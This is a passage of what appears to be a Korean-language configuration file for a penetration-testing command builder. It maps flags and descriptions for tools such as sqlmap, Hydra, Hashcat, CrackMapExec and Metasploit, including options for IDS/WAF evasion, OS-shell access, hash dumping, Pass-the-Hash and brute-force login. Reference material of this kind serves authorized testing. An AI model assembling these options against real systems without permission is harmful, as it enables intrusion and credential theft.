          { id: 'vhost', flag: '-vhost', label: '가상 호스트 지정', description: 'Host 헤더를 지정한 값으로 바꿔 점검합니다.', needsValue: true, placeholder: '도메인' },
          { id: 'useproxy', flag: '-useproxy', label: '프록시 사용', description: '지정한 프록시를 통해 점검 트래픽을 전달합니다.', needsValue: true, placeholder: 'http://proxy:포트' },
          { id: 'evasion', flag: '-evasion', label: 'IDS 회피 기법 적용', description: '특정 인코딩 기법으로 탐지 우회를 시도합니다.', needsValue: true, placeholder: '기법 번호' },
          { id: 'mutate', flag: '-mutate', label: '추가 추측 기법 지정', description: '파일·디렉터리·사용자명을 추가로 추측하는 기법을 지정합니다.', needsValue: true, placeholder: '기법 번호' },
          { id: 'timeout', flag: '-timeout', label: '요청 타임아웃 지정', description: '응답을 기다리는 최대 시간을 초 단위로 지정합니다.', needsValue: true, placeholder: '초' },
          { id: 'maxtime', flag: '-maxtime', label: '최대 실행 시간 지정', description: '지정한 시간이 지나면 점검을 중단합니다.', needsValue: true, placeholder: '예: 1h' },
          { id: 'no404', flag: '-no404', label: '404 페이지 자동 감지 끄기', description: '커스텀 404 페이지 때문에 오탐이 발생할 때 사용합니다.' },
          { id: 'nolookup', flag: '-nolookup', label: '역방향 DNS 조회 생략', description: '호스트명 조회 과정을 건너뛰어 속도를 높입니다.' },
          { id: 'nocache', flag: '-nocache', label: '캐시 미사용', description: '이전 점검 결과 캐시를 쓰지 않고 새로 점검합니다.' },
        ],
      },
      {
        id: 'nuclei', name: 'Nuclei', base: 'nuclei', targetPlaceholder: '대상 URL',
        options: [
          { id: 'u', flag: '-u', label: '대상 URL', description: '취약점 스캔을 수행할 대상 URL을 지정합니다.', needsValue: true, placeholder: 'https://example.com' },
          { id: 't', flag: '-t', label: '템플릿 경로/태그', description: '사용할 특정 템플릿 파일이나 디렉터리를 지정합니다.', needsValue: true, placeholder: 'templates/exposed-panels' },
          { id: 'severity', flag: '-severity', label: '심각도 필터', description: '지정한 심각도의 템플릿만 실행합니다.', needsValue: true, placeholder: 'critical,high' },
          { id: 'tags', flag: '-tags', label: '태그 필터', description: '특정 태그가 포함된 템플릿만 실행합니다.', needsValue: true, placeholder: 'cve,exposure' },
          { id: 'as', flag: '-as', label: '자동 스캔', description: '대상 기술 스택을 탐지해 맞는 템플릿을 자동으로 선택해 스캔합니다.' },
          { id: 'headless', flag: '-headless', label: 'Headless 브라우저 사용', description: 'JS 렌더링이 필요한 템플릿을 실행하기 위해 headless 브라우저를 사용합니다.' },
          { id: 'rl', flag: '-rl', label: '속도 제한(Rate Limit)', description: '초당 요청 수를 제한해 대상 부하를 줄입니다.', needsValue: true, placeholder: '10' },
          { id: 'c', flag: '-c', label: '동시성(Concurrency)', description: '동시에 실행할 템플릿 수를 지정합니다.', needsValue: true, placeholder: '25' },
          { id: 'json-export', flag: '-json-export', label: 'JSON 결과 저장', description: '스캔 결과를 JSON 파일로 저장합니다.', needsValue: true, placeholder: 'result.json' },
          { id: 'nc', flag: '-nc', label: '색상 출력 제거', description: '터미널 색상 코드를 제거해 로그 저장을 쉽게 합니다.' },
          { id: 'header', flag: '-H', label: '커스텀 헤더 추가', description: '인증이나 특수한 가상 호스트에 필요한 HTTP 헤더를 각 요청에 추가합니다.', needsValue: true, placeholder: 'Authorization: Bearer ...' },
          { id: 'exclude-tags', flag: '-etags', label: '태그 제외', description: '특정 태그가 붙은 템플릿을 제외해 점검 범위를 좁힙니다.', needsValue: true, placeholder: 'dos,fuzz' },
          { id: 'timeout', flag: '-timeout', label: '요청 타임아웃', description: '응답을 기다릴 최대 시간을 초 단위로 지정합니다.', needsValue: true, placeholder: '10' },
        ],
      },
      {
        id: 'burp-suite', name: 'Burp Suite', base: '', joiner: '\n',
        note: 'GUI 도구라 명령줄 대신 자주 쓰는 공격 모드·기능을 정리했습니다. Turbo Intruder 스크립트 템플릿은 아래 "목적별 권장 명령"에 있습니다.',
        options: [
          { id: 'sniper', flag: 'Sniper', label: 'Intruder — Sniper', description: '페이로드 위치 1곳에 워드리스트 하나를 순차 대입합니다(단일 파라미터 퍼징 기본값).' },
          { id: 'battering-ram', flag: 'Battering ram', label: 'Intruder — Battering ram', description: '같은 페이로드를 여러 위치에 동시에 대입합니다(예: 여러 파라미터에 같은 XSS 페이로드).' },
          { id: 'pitchfork', flag: 'Pitchfork', label: 'Intruder — Pitchfork', description: '여러 위치에 각각 다른 워드리스트를 같은 순번으로 짝지어 대입합니다(예: user:pass 쌍 파일).' },
          { id: 'cluster-bomb', flag: 'Cluster bomb', label: 'Intruder — Cluster bomb', description: '여러 위치에 여러 워드리스트를 모든 조합으로 대입합니다(예: 사용자명×비밀번호 전수 조합).' },
          { id: 'turbo-intruder-open', flag: 'Intruder 우클릭 → Extensions → Turbo Intruder', label: 'Turbo Intruder 실행 경로', description: '표준 Intruder보다 훨씬 빠르게 대량 요청을 보낼 때 사용합니다(스크립트는 아래 권장 명령 참고).' },
          { id: 'match-replace', flag: 'Proxy → Match and Replace', label: '요청/응답 자동 치환', description: '특정 헤더·값을 모든 요청/응답에서 자동으로 바꿔 세션 유지·우회 테스트를 반복 설정 없이 수행합니다.' },
          { id: 'collaborator', flag: 'Burp Collaborator', label: 'OOB 상호작용 탐지', description: 'SSRF·블라인드 XXE·커맨드 인젝션처럼 응답에 직접 드러나지 않는 취약점을 외부 콜백으로 탐지합니다.' },
          { id: 'repeater', flag: '요청 우클릭 → Send to Repeater', label: 'Repeater 수동 재전송', description: '요청을 반복 수정·전송하며 응답 차이를 비교합니다.' },
          { id: 'sequencer', flag: 'Proxy → HTTP history → 토큰 우클릭 → Send to Sequencer', label: 'Sequencer 토큰 분석', description: '세션 토큰의 무작위성과 예측 가능성을 표본 기반으로 분석합니다.' },
          { id: 'proxy-scope', flag: 'Proxy → Scope → Include in scope / Proxy → Intercept', label: 'Proxy 범위·인터셉트 설정', description: '허가된 호스트만 범위에 포함하고 요청 가로채기를 필요할 때 켭니다.' },
          { id: 'comparer', flag: '요청/응답 우클릭 → Send to Comparer', label: 'Comparer 응답 비교', description: '두 요청 또는 응답을 비교해 변경된 부분을 확인합니다.' },
          { id: 'extender', flag: 'Extensions → BApp Store', label: 'Extender / BApp Store', description: '확장 기능을 찾아 설치·관리합니다. 승인된 확장만 사용합니다.' },
        ],
      },
      {
        id: 'sqlmap', name: 'sqlmap', base: 'sqlmap',
        options: [
          { id: 'u', flag: '-u', label: '대상 URL 지정', description: '파라미터가 포함된 점검 대상 URL을 지정합니다.', needsValue: true, placeholder: 'URL' },
          { id: 'request-file', flag: '-r', label: '요청 파일 불러오기', description: 'Burp 등에서 저장한 raw HTTP 요청을 읽어 세션·헤더·본문을 함께 점검합니다.', needsValue: true, placeholder: 'request.txt' },
          { id: 'batch', flag: '--batch', label: '자동 진행', description: '확인 질문에 기본값으로 자동 응답해 대화 없이 진행합니다.' },
          { id: 'dbs', flag: '--dbs', label: '데이터베이스 목록 조회', description: '접근 가능한 데이터베이스 이름을 나열합니다.' },
          { id: 'current-db', flag: '--current-db', label: '현재 데이터베이스 확인', description: '연결에 사용 중인 데이터베이스 이름을 확인합니다.' },
          { id: 'current-user', flag: '--current-user', label: '현재 접속 계정 확인', description: '현재 로그인된 데이터베이스 계정을 확인합니다.' },
          { id: 'is-dba', flag: '--is-dba', label: 'DBA 권한 여부 확인', description: '현재 계정이 관리자(DBA) 권한을 가졌는지 확인합니다.' },
          { id: 'tables', flag: '--tables', label: '테이블 목록 조회', description: '지정한 데이터베이스의 테이블을 나열합니다.' },
          { id: 'columns', flag: '--columns', label: '컬럼 목록 조회', description: '지정한 테이블의 컬럼을 나열합니다.' },
          { id: 'dump', flag: '--dump', label: '데이터 덤프', description: '지정한 테이블의 실제 데이터를 추출합니다.' },
          { id: 'data', flag: '--data', label: 'POST 데이터 지정', description: '폼 데이터를 통해 전달되는 파라미터를 점검할 때 사용합니다.', needsValue: true, placeholder: "'id=1&name=a'" },
          { id: 'cookie', flag: '--cookie', label: '쿠키 지정', description: '로그인 세션이 필요한 페이지를 점검할 때 사용합니다.', needsValue: true, placeholder: "'PHPSESSID=...'" },
          { id: 'p', flag: '-p', label: '테스트할 파라미터 지정', description: '여러 파라미터 중 특정 파라미터만 골라 점검합니다.', needsValue: true, placeholder: '파라미터명' },
          { id: 'level', flag: '--level', label: '테스트 강도 설정', description: '값이 높을수록 더 많은 페이로드 조합을 시도합니다.', needsValue: true, placeholder: '1~5' },
          { id: 'risk', flag: '--risk', label: '위험도 설정', description: '값이 높을수록 더 공격적인 페이로드를 시도합니다.', needsValue: true, placeholder: '1~3' },
          { id: 'technique', flag: '--technique', label: '사용할 인젝션 기법 지정', description: 'B(불리언)·T(시간)·U(유니온)·E(에러) 등 시도할 기법을 좁힙니다.', needsValue: true, placeholder: 'BEUST 조합' },
          { id: 'dbms', flag: '--dbms', label: '대상 DBMS 지정', description: '이미 알고 있는 DBMS 종류를 지정해 탐지 속도를 높입니다.', needsValue: true, placeholder: 'MySQL 등' },
          { id: 'threads', flag: '--threads', label: '동시 요청 스레드 수', description: '병렬로 보낼 요청 수를 지정해 속도를 높입니다.', needsValue: true, placeholder: '숫자' },
          { id: 'time-sec', flag: '--time-sec', label: '시간 기반 지연 시간 지정', description: '시간 기반 블라인드 인젝션에서 사용할 지연 시간(초)입니다.', needsValue: true, placeholder: '초' },
          { id: 'tamper', flag: '--tamper', label: 'WAF 우회 스크립트 지정', description: '페이로드를 변형해 필터링 우회를 시도합니다.', needsValue: true, placeholder: 'space2comment 등' },
          { id: 'proxy', flag: '--proxy', label: '프록시 사용', description: '지정한 프록시를 통해 요청을 전송합니다.', needsValue: true, placeholder: 'http://proxy:포트' },
          { id: 'tor', flag: '--tor', label: 'Tor 네트워크 사용', description: 'Tor를 통해 요청을 전송해 발신지를 숨깁니다.' },
          { id: 'users', flag: '--users', label: '전체 사용자 목록 조회', description: '데이터베이스에 등록된 전체 사용자 계정을 나열합니다.' },
          { id: 'passwords', flag: '--passwords', label: '비밀번호 해시 조회', description: '사용자 계정의 비밀번호 해시 값을 조회합니다.' },
          { id: 'privileges', flag: '--privileges', label: '사용자 권한 목록 조회', description: '각 계정에 부여된 권한을 나열합니다.' },
          { id: 'forms', flag: '--forms', label: '폼 자동 탐지', description: '페이지 내 입력 폼을 자동으로 찾아 점검합니다.' },
          { id: 'random-agent', flag: '--random-agent', label: 'User-Agent 무작위화', description: '매 요청마다 다른 브라우저인 것처럼 위장합니다.' },
          { id: 'os-shell', flag: '--os-shell', label: 'OS 셸 획득 시도', description: '인젝션을 통해 운영체제 명령 실행을 시도합니다.' },
        ],
      },
      {
        id: 'gobuster', name: 'Gobuster', base: 'gobuster dir',
        note: 'dir(디렉터리·파일 탐색) 모드 기준입니다. gobuster dns, gobuster vhost 등 다른 하위 모드도 있습니다.',
        options: [
          { id: 'u', flag: '-u', label: '대상 URL 지정', description: '디렉터리·파일을 탐색할 대상 URL을 지정합니다.', needsValue: true, placeholder: 'URL' },
          { id: 'w', flag: '-w', label: '워드리스트 지정', description: '시도할 디렉터리·파일 이름 목록입니다.', needsValue: true, placeholder: '워드리스트 경로' },
          { id: 'x', flag: '-x', label: '확인할 확장자 지정', description: '검색에 포함할 파일 확장자를 지정합니다.', needsValue: true, placeholder: 'php,txt 등' },
          { id: 't', flag: '-t', label: '스레드 수 지정', description: '동시 요청 수를 지정합니다.', needsValue: true, placeholder: '숫자' },
          { id: 'k', flag: '-k', label: 'SSL 인증서 검증 생략', description: '자체 서명 인증서를 쓰는 대상에도 접속을 허용합니다.' },
          { id: 'H', flag: '-H', label: '요청 헤더 추가', description: '인증 토큰 등 커스텀 헤더가 필요할 때 사용합니다.', needsValue: true, placeholder: "'Authorization: Bearer ...'" },
          { id: 'c', flag: '-c', label: '쿠키 지정', description: '로그인 세션이 필요한 페이지를 탐색할 때 사용합니다.', needsValue: true, placeholder: '쿠키 값' },
          { id: 'a', flag: '-a', label: 'User-Agent 지정', description: '요청에 사용할 User-Agent 문자열을 지정합니다.', needsValue: true, placeholder: 'User-Agent 값' },
          { id: 'r', flag: '-r', label: '리다이렉트 따라가기', description: '302 등 리다이렉트 응답을 자동으로 따라갑니다.' },
          { id: 'q', flag: '-q', label: '배너 출력 생략', description: '시작 배너 없이 결과만 간결하게 표시합니다.' },
          { id: 'o', flag: '-o', label: '결과 저장', description: '탐색 결과를 파일로 저장합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'b', flag: '-b', label: '제외 상태 코드', description: '반복되는 응답 상태 코드를 결과에서 제외합니다.', needsValue: true, placeholder: '404,403' },
        ],
      },
      {
        id: 'ffuf', name: 'ffuf', base: 'ffuf',
        note: 'FUZZ 키워드가 실제로 대입될 위치를 표시합니다(예: URL이나 헤더 값 안에 FUZZ를 넣어 사용).',
        options: [
          { id: 'u', flag: '-u', label: '대상 URL 지정', description: '퍼징 위치를 FUZZ로 표시한 대상 URL을 지정합니다.', needsValue: true, placeholder: 'https://target/FUZZ' },
          { id: 'w', flag: '-w', label: '워드리스트 지정', description: 'FUZZ 자리에 대입할 단어 목록입니다.', needsValue: true, placeholder: '워드리스트 경로' },
          { id: 'mc', flag: '-mc', label: '표시할 응답 코드 지정', description: '결과에 포함할 HTTP 상태 코드를 지정합니다.', needsValue: true, placeholder: '200,301,302' },
          { id: 'fc', flag: '-fc', label: '제외할 응답 코드 지정', description: '결과에서 제외할 HTTP 상태 코드를 지정합니다.', needsValue: true, placeholder: '404' },
          { id: 'fs', flag: '-fs', label: '특정 응답 크기 제외', description: '반복되는 기본 응답을 크기 기준으로 걸러낼 때 사용합니다.', needsValue: true, placeholder: '바이트 수' },
          { id: 't', flag: '-t', label: '동시 요청 수 지정', description: '병렬로 보낼 요청 수를 지정합니다.', needsValue: true, placeholder: '숫자' },
          { id: 'H', flag: '-H', label: '요청 헤더 추가', description: '헤더 값에도 FUZZ를 넣어 헤더 기반 퍼징을 할 수 있습니다.', needsValue: true, placeholder: "'X-Forwarded-For: FUZZ'" },
          { id: 'recursion', flag: '-recursion', label: '디렉터리 재귀 탐색', description: '발견한 디렉터리 안에서도 워드리스트 탐색을 반복합니다.' },
          { id: 'recursion-depth', flag: '-recursion-depth', label: '재귀 깊이 제한', description: '디렉터리 재귀 탐색의 최대 단계 수를 정합니다.', needsValue: true, placeholder: '2' },
          { id: 'ac', flag: '-ac', label: '자동 필터 보정', description: '기본 응답을 자동으로 파악해 반복 응답을 필터링합니다.' },
          { id: 'X', flag: '-X', label: 'HTTP 메서드 지정', description: '퍼징 요청에 사용할 HTTP 메서드를 지정합니다.', needsValue: true, placeholder: 'POST' },
          { id: 'd', flag: '-d', label: '요청 본문 지정', description: 'POST 등의 본문에 FUZZ를 넣어 본문 값을 퍼징합니다.', needsValue: true, placeholder: 'username=FUZZ' },
        ],
      },
      {
        id: 'wpscan', name: 'WPScan', base: 'wpscan',
        options: [
          { id: 'url', flag: '--url', label: '대상 사이트 지정', description: '점검할 워드프레스 사이트의 URL을 지정합니다.', needsValue: true, placeholder: 'URL' },
          { id: 'enumerate', flag: '--enumerate', label: '열거 항목 지정', description: 'p(플러그인)·t(테마)·u(사용자) 등 조사할 대상을 지정합니다.', needsValue: true, placeholder: 'p,t,u' },
          { id: 'api-token', flag: '--api-token', label: '취약점 DB API 토큰 지정', description: 'WPScan Vulnerability Database 조회에 사용할 토큰을 지정합니다.', needsValue: true, placeholder: 'API 토큰' },
          { id: 'usernames', flag: '--usernames', label: '대입 시도할 사용자명 목록', description: '무차별 대입에 시도할 사용자명 목록 파일을 지정합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 'passwords', flag: '--passwords', label: '비밀번호 무차별 대입', description: '지정한 비밀번호 목록으로 로그인을 시도합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 'random-user-agent', flag: '--random-user-agent', label: 'User-Agent 무작위화', description: '매 요청마다 다른 브라우저인 것처럼 위장합니다.' },
          { id: 'detection-mode', flag: '--detection-mode', label: '탐지 모드 지정', description: '수동·공격적 탐지와 혼합 모드 중 점검 방식을 선택합니다.', needsValue: true, placeholder: 'mixed/aggressive/passive' },
          { id: 'threads', flag: '-t', label: '스레드 수 지정', description: '동시 요청 수를 조절해 점검 부하를 관리합니다.', needsValue: true, placeholder: '5' },
        ],
      },
    ],
  },
  {
    id: 'credential-attack',
    name: '인증 / 크리덴셜 공격',
    tools: [
      {
        id: 'hydra', name: 'Hydra', base: 'hydra', targetPlaceholder: '대상 IP 서비스명(ssh, ftp 등)', stripUrlScheme: true,
        options: [
          { id: 'l', flag: '-l', label: '단일 사용자명', description: '시도할 사용자명 하나를 지정합니다.', needsValue: true, placeholder: '사용자명' },
          { id: 'P', flag: '-P', label: '비밀번호 목록 파일', description: '여러 비밀번호가 담긴 파일을 지정합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 't', flag: '-t', label: '동시 시도 스레드 수', description: '병렬로 시도할 작업 수를 지정합니다.', needsValue: true, placeholder: '숫자' },
          { id: 'L', flag: '-L', label: '사용자명 목록 파일', description: '여러 사용자명이 담긴 파일을 지정합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 'f', flag: '-f', label: '첫 성공 시 중단', description: '유효한 계정을 하나 찾으면 즉시 종료합니다.' },
          { id: 'V', flag: '-V', label: '시도 내용 상세 출력', description: '매 시도마다 사용한 계정·비밀번호를 화면에 표시합니다.' },
          { id: 'o', flag: '-o', label: '결과를 파일로 저장', description: '찾아낸 계정·비밀번호를 파일에 기록합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'e', flag: '-e', label: '기본 자격증명 추가 시도', description: "'nsr' 조합(빈 값, 사용자명=비밀번호, 역순)을 추가로 시도합니다.", needsValue: true, placeholder: 'nsr' },
          { id: 'M', flag: '-M', label: '대상 목록 파일 지정', description: '여러 대상을 한 번에 지정해 순차적으로 시도합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 'C', flag: '-C', label: "'user:pass' 조합 파일 지정", description: '사용자명·비밀번호 쌍이 미리 정해진 목록을 사용합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 'R', flag: '-R', label: '이전 세션 복원', description: '중단된 시도를 이전 지점부터 이어서 진행합니다.' },
          { id: 'p', flag: '-p', label: '단일 비밀번호', description: '시도할 비밀번호 하나를 지정합니다.', needsValue: true, placeholder: '비밀번호' },
          { id: 's', flag: '-s', label: '포트 지정', description: '기본 포트가 아닐 때 사용합니다.', needsValue: true, placeholder: '포트' },
        ],
      },
      {
        id: 'john', name: 'John the Ripper', base: 'john', targetPlaceholder: '해시 파일 경로',
        options: [
          { id: 'wordlist', flag: '--wordlist', label: '사전 파일로 크래킹', description: '지정한 단어 목록을 하나씩 대입해 시도합니다.', needsValue: true, placeholder: '워드리스트 경로' },
          { id: 'rules', flag: '--rules', label: '규칙 기반 변형 적용', description: '사전 단어에 대소문자·특수문자 치환 등 변형을 자동 적용합니다.' },
          { id: 'format', flag: '--format', label: '해시 형식 지정', description: '해시 종류를 명시해 인식 오류를 줄입니다.', needsValue: true, placeholder: 'nt, sha512crypt 등' },
          { id: 'show', flag: '--show', label: '크래킹 결과 표시', description: '지정한 해시 파일에서 이미 찾아낸 비밀번호를 보여줍니다.' },
          { id: 'incremental', flag: '--incremental', label: '무차별 대입 모드', description: '사전 없이 가능한 모든 문자 조합을 순차적으로 시도합니다.' },
          { id: 'session', flag: '--session', label: '세션 이름 지정', description: '중단된 작업을 이어서 진행할 때 사용할 이름을 지정합니다.', needsValue: true, placeholder: '세션명' },
          { id: 'pot', flag: '--pot', label: '결과 저장 파일 지정', description: '크래킹 결과를 저장할 파일 경로를 지정합니다.', needsValue: true, placeholder: '파일 경로' },
          { id: 'single', flag: '--single', label: '단일 크랙 모드', description: '계정 정보에서 파생한 후보를 사용해 약한 비밀번호를 확인합니다.' },
          { id: 'mask', flag: '--mask', label: '마스크 기반 대입', description: '알려진 문자 패턴에 맞춰 후보를 생성합니다.', needsValue: true, placeholder: '?u?l?l?l?d?d' },
        ],
      },
      {
        id: 'hashcat', name: 'Hashcat', base: 'hashcat', targetPlaceholder: '해시 파일 워드리스트',
        options: [
          { id: 'm', flag: '-m', label: '해시 유형 지정', description: '크래킹할 해시의 종류를 번호로 지정합니다.', needsValue: true, placeholder: '0(MD5), 1000(NTLM) 등' },
          { id: 'a', flag: '-a', label: '공격 모드 지정', description: '0(사전 공격), 3(무차별 대입) 등 공격 방식을 지정합니다.', needsValue: true, placeholder: '0 또는 3' },
          { id: 'status', flag: '--status', label: '진행 상황 주기적 출력', description: '크래킹 진행률과 속도를 주기적으로 화면에 표시합니다.' },
          { id: 'o', flag: '-o', label: '결과 저장 파일 지정', description: '크래킹된 결과를 저장할 파일을 지정합니다.', needsValue: true, placeholder: '파일명' },
          { id: 'force', flag: '--force', label: '경고 무시하고 강제 실행', description: 'GPU 드라이버 관련 경고 등을 무시하고 실행합니다.' },
          { id: 'show', flag: '--show', label: '이미 크랙된 결과만 표시', description: '재계산 없이 기존에 찾아낸 비밀번호만 보여줍니다.' },
          { id: 'rule-file', flag: '-r', label: '규칙 파일 지정', description: '단어 후보에 적용할 변형 규칙 파일을 지정합니다.', needsValue: true, placeholder: 'rules/best64.rule' },
          { id: 'increment', flag: '--increment', label: '마스크 증분 모드', description: '최소 길이부터 마스크 길이를 단계적으로 늘려 후보를 생성합니다.' },
        ],
      },
    ],
  },
  {
    id: 'internal-network',
    name: '내부망 (AD/SMB)',
    tools: [
      {
        id: 'enum4linux', name: 'enum4linux', base: 'enum4linux', targetPlaceholder: '대상 IP', stripUrlScheme: true,
        options: [
          { id: 'a', flag: '-a', label: '전체 열거 실행', description: '사용자·그룹·공유·정책 등을 한 번에 모두 조회합니다.' },
          { id: 'U', flag: '-U', label: '사용자 목록 조회', description: 'SMB를 통해 사용자 계정 목록을 조회합니다.' },
          { id: 'S', flag: '-S', label: '공유 폴더 목록 조회', description: '공개된 SMB 공유 폴더 목록을 조회합니다.' },
          { id: 'G', flag: '-G', label: '그룹 목록 조회', description: '등록된 그룹 목록을 조회합니다.' },
          { id: 'P', flag: '-P', label: '비밀번호 정책 조회', description: '계정 잠금·비밀번호 정책 설정을 조회합니다.' },
          { id: 'o', flag: '-o', label: 'OS 정보 조회', description: '대상의 운영체제 정보를 조회합니다.' },
        ],
      },
      {
        id: 'crackmapexec', name: 'CrackMapExec / NetExec', base: 'crackmapexec smb', targetPlaceholder: '대상 IP', stripUrlScheme: true,
        options: [
          { id: 'u', flag: '-u', label: '사용자명 지정', description: '인증에 사용할 사용자명을 지정합니다.', needsValue: true, placeholder: '사용자명' },
          { id: 'p', flag: '-p', label: '비밀번호 지정', description: '인증에 사용할 비밀번호를 지정합니다.', needsValue: true, placeholder: '비밀번호' },
          { id: 'H', flag: '-H', label: 'NTLM 해시로 인증', description: '비밀번호 대신 해시 값으로 인증을 시도합니다(Pass-the-Hash).', needsValue: true, placeholder: 'NTLM 해시' },
          { id: 'shares', flag: '--shares', label: '공유 폴더 목록 조회', description: '접근 가능한 SMB 공유 폴더 목록을 조회합니다.' },
          { id: 'sam', flag: '--sam', label: 'SAM 데이터베이스 덤프 시도', description: '로컬 계정 해시를 추출합니다(관리자 권한 필요).' },
          { id: 'x', flag: '-x', label: '원격 명령 실행 시도', description: '인증에 성공하면 지정한 명령을 원격에서 실행합니다.', needsValue: true, placeholder: '실행할 명령' },
          { id: 'local-auth', flag: '--local-auth', label: '로컬 계정 인증', description: '도메인 계정 대신 대상 시스템의 로컬 계정으로 인증합니다.' },
        ],
      },
    ],
  },
  {
    id: 'exploitation',
    name: '익스플로잇 프레임워크',
    tools: [
      {
        id: 'msf-precondition-review', name: 'Metasploit 사전조건 검토', base: '', options: [],
        note: 'CVE 또는 모듈 경로에 대한 로컬 search/info 조회 명령과 사전조건 확인 항목을 제공합니다. check·run·exploit 등 실제 대상 요청·공격 명령은 생성하지 않습니다.',
      },
      {
        id: 'metasploit', name: 'Metasploit (msfconsole) 콘솔 명령어', base: '', joiner: '\n',
        note: 'msfconsole을 실행한 뒤 콘솔 안에서 입력하는 명령어들입니다.',
        options: [
          { id: 'search', flag: 'search 대상키워드', label: '모듈 검색', description: '이름·CVE 등 키워드로 사용할 익스플로잇/스캐너 모듈을 찾습니다.' },
          { id: 'use', flag: 'use 모듈경로', label: '모듈 선택', description: '검색 결과에서 확인한 모듈 경로를 지정해 불러옵니다.' },
          { id: 'show-options', flag: 'show options', label: '설정 항목 표시', description: '현재 불러온 모듈에 필요한 옵션 목록을 보여줍니다.' },
          { id: 'set', flag: 'set RHOSTS 대상IP', label: '옵션 값 설정', description: '대상, 포트 등 모듈에 필요한 옵션 값을 지정합니다.' },
          { id: 'set-payload', flag: 'set PAYLOAD 페이로드명', label: '페이로드 지정', description: '공격 성공 시 실행할 셸코드·에이전트 종류를 지정합니다.' },
          { id: 'exploit', flag: 'exploit', label: '공격 실행', description: '설정한 모듈과 옵션값으로 실제 공격을 시작합니다.' },
          { id: 'check', flag: 'check', label: '취약 여부 사전 확인', description: '모듈 실행 전에 대상이 취약한지 확인 가능한지 검사합니다.' },
          { id: 'info', flag: 'info 모듈경로', label: '모듈 상세 정보', description: '선택한 모듈의 설명·참고 자료·요구 사항을 조회합니다.' },
          { id: 'sessions', flag: 'sessions -l', label: '활성 세션 목록 확인', description: '공격에 성공해 열린 세션 목록을 확인합니다.' },
          { id: 'background', flag: 'background', label: '세션 백그라운드 전환', description: '현재 세션을 유지한 채 콘솔로 돌아갑니다.' },
        ],
      },
    ],
  },
  {
    id: 'linux',
    name: 'Linux 명령어',
    tools: [
      {
        id: 'find', name: 'find', base: 'find .',
        options: [
          { id: 'name', flag: '-name', label: '이름으로 검색', description: '지정한 패턴과 일치하는 파일을 찾습니다.', needsValue: true, placeholder: "'*.php'" },
          { id: 'type-f', flag: '-type f', label: '파일만 검색', description: '디렉터리는 제외하고 파일만 찾습니다.' },
          { id: 'type-d', flag: '-type d', label: '디렉터리만 검색', description: '파일은 제외하고 디렉터리만 찾습니다.' },
          { id: 'perm', flag: '-perm', label: '권한으로 검색', description: 'SUID(4000) 등 특정 권한이 설정된 파일을 찾을 때 사용합니다.', needsValue: true, placeholder: '4000' },
          { id: 'exec', flag: '-exec', label: '검색 결과에 명령 실행', description: '찾은 파일마다 지정한 명령을 실행합니다.', needsValue: true, placeholder: "ls -l {} \\;" },
          { id: 'maxdepth', flag: '-maxdepth', label: '검색 깊이 제한', description: '하위 디렉터리를 몇 단계까지 검색할지 지정합니다.', needsValue: true, placeholder: '2' },
          { id: 'user', flag: '-user', label: '소유자로 검색', description: '지정한 사용자가 소유한 파일만 찾습니다.', needsValue: true, placeholder: '사용자명' },
          { id: 'newer', flag: '-newer', label: '특정 파일보다 최근에 수정된 파일 검색', description: '지정한 기준 파일보다 나중에 변경된 파일을 찾습니다.', needsValue: true, placeholder: '기준 파일 경로' },
          { id: 'mtime', flag: '-mtime', label: '수정 시간으로 검색', description: '최근 변경된 파일을 찾을 때 사용합니다.', needsValue: true, placeholder: '-1' },
          { id: 'delete', flag: '-delete', label: '찾은 파일 삭제', description: '조건에 맞는 파일을 바로 삭제합니다 — 되돌릴 수 없으니 주의가 필요합니다.' },
        ],
      },
      {
        id: 'grep', name: 'grep', base: 'grep', targetPlaceholder: "'패턴' 파일",
        options: [
          { id: 'r', flag: '-r', label: '재귀 검색', description: '하위 디렉터리까지 모두 검색합니다.' },
          { id: 'i', flag: '-i', label: '대소문자 무시', description: '대소문자 구분 없이 검색합니다.' },
          { id: 'n', flag: '-n', label: '줄 번호 표시', description: '일치한 줄의 번호를 함께 표시합니다.' },
          { id: 'v', flag: '-v', label: '반전 검색', description: '패턴과 일치하지 않는 줄만 출력합니다.' },
          { id: 'w', flag: '-w', label: '단어 단위로 일치', description: '부분 문자열이 아닌 완전한 단어만 찾습니다.' },
          { id: 'l', flag: '-l', label: '파일명만 출력', description: '일치하는 파일의 이름만 출력합니다.' },
          { id: 'o', flag: '-o', label: '일치한 부분만 출력', description: '줄 전체가 아니라 매칭된 문자열만 보여줍니다.' },
          { id: 'c', flag: '-c', label: '일치하는 줄 개수만 출력', description: '내용 대신 일치한 줄의 개수만 보여줍니다.' },
          { id: 'A', flag: '-A', label: '뒤 N줄 함께 출력', description: '일치한 줄 다음에 오는 줄도 함께 보여줍니다.', needsValue: true, placeholder: '3' },
          { id: 'B', flag: '-B', label: '앞 N줄 함께 출력', description: '일치한 줄 이전에 있는 줄도 함께 보여줍니다.', needsValue: true, placeholder: '3' },
          { id: 'E', flag: '-E', label: '확장 정규식 사용', description: '더 복잡한 정규식 문법을 쓸 수 있습니다.' },
        ],
      },
      {
        id: 'netstat-linux', name: 'netstat', base: 'netstat',
        options: [
          { id: 't', flag: '-t', label: 'TCP 연결 표시', description: 'TCP 연결만 표시합니다.' },
          { id: 'u', flag: '-u', label: 'UDP 연결 표시', description: 'UDP 연결만 표시합니다.' },
          { id: 'l', flag: '-l', label: '리슨 소켓만 표시', description: '연결 대기 중인 소켓만 표시합니다.' },
          { id: 'n', flag: '-n', label: '숫자로 표시', description: '이름 조회 없이 주소·포트를 숫자로 빠르게 표시합니다.' },
          { id: 'p', flag: '-p', label: '프로세스 정보 표시', description: '소켓을 사용 중인 프로세스명·PID를 표시합니다.' },
          { id: 'c', flag: '-c', label: '주기적으로 갱신하며 표시', description: '결과를 한 번만 보여주지 않고 계속 갱신해서 보여줍니다.' },
        ],
      },
      {
        id: 'chmod', name: 'chmod', base: 'chmod', targetPlaceholder: '대상 파일·디렉터리',
        options: [
          { id: 'x', flag: '+x', label: '실행 권한 추가', description: '파일에 실행 권한을 부여합니다.' },
          { id: '755', flag: '755', label: '소유자 전체·나머지 읽기/실행', description: '실행 파일·디렉터리에 흔히 쓰이는 표준 권한입니다.' },
